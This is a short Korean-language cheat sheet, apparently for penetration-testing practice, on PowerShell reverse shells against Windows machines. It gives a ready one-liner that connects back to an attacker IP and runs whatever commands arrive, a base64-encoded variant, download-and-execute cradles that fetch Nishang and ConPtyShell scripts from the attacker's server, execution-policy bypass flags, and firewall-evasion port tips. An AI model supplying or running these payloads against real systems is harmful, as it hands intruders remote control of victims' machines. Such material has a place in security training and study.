# PowerShell

# 리버스쉘 — PowerShell (Windows)

---

## 기본 (한 줄)

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<칼리IP>',4444);$stream =$client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i =$stream.Read($bytes, 0,$bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 =$sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
-nop는 PowerShell 프로필을 읽지 않고, -c는 뒤의 명령을 실행한다. TcpClient가 리스너에 연결하고, Read()로 받은 명령을 iex가 실행한다. 실행 결과는 Write()로 연결에 다시 전송한다.

---

## UTF-16LE Base64 (인코딩 실행)
```bash
# 칼리에서 인코딩 생성
cat > reverse.ps1 <<'EOF'
$client = New-Object System.Net.Sockets.TCPClient('<칼리IP>',4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535 | ForEach-Object { 0 }
while (($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
    $data = (New-Object System.Text.ASCIIEncoding).GetString($bytes, 0, $i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '
    $sendbyte = [text.encoding]::ASCII.GetBytes($sendback2)
    $stream.Write($sendbyte, 0, $sendbyte.Length)
    $stream.Flush()
}
$client.Close()
EOF

iconv -f UTF-8 -t UTF-16LE reverse.ps1 | base64 -w0
```

```bash
powershell -enc <base64결과>
```

---

## Nishang — Invoke-PowerShellTcp

```powershell
# 메모리에서 직접 로드 + 실행
IEX(New-Object Net.WebClient).DownloadString('http://<칼리IP>/Invoke-PowerShellTcp.ps1')
Invoke-PowerShellTcp -Reverse -IPAddress <칼리IP> -Port 4444
```

---

## PowerShell 실행 정책 우회

```bash
powershell -ep bypass
powershell -ExecutionPolicy Bypass
powershell -ExecutionPolicy Unrestricted
powershell -nop -ep bypass -c "..."
```

---

## ConPtyShell (완전한 인터랙티브 쉘)

```powershell
IEX(New-Object Net.WebClient).DownloadString('http://<칼리IP>/Invoke-ConPtyShell.ps1')
Invoke-ConPtyShell <칼리IP> 4444
```

---

## cmd에서 PowerShell 실행

```bash
powershell -c "$client = New-Object System.Net.Sockets.TCPClient..."
```

---

## 팁

- `-enc`는 명령을 인코딩해 전달하는 옵션이며, Base64 인코딩이나 `-ep bypass`만으로 Defender/AMSI 탐지가 우회되지는 않음
- 443, 80, 8080 포트가 방화벽 통과 유리
- `rlwrap nc -lvnp 4444` 로 리스너 열면 편함
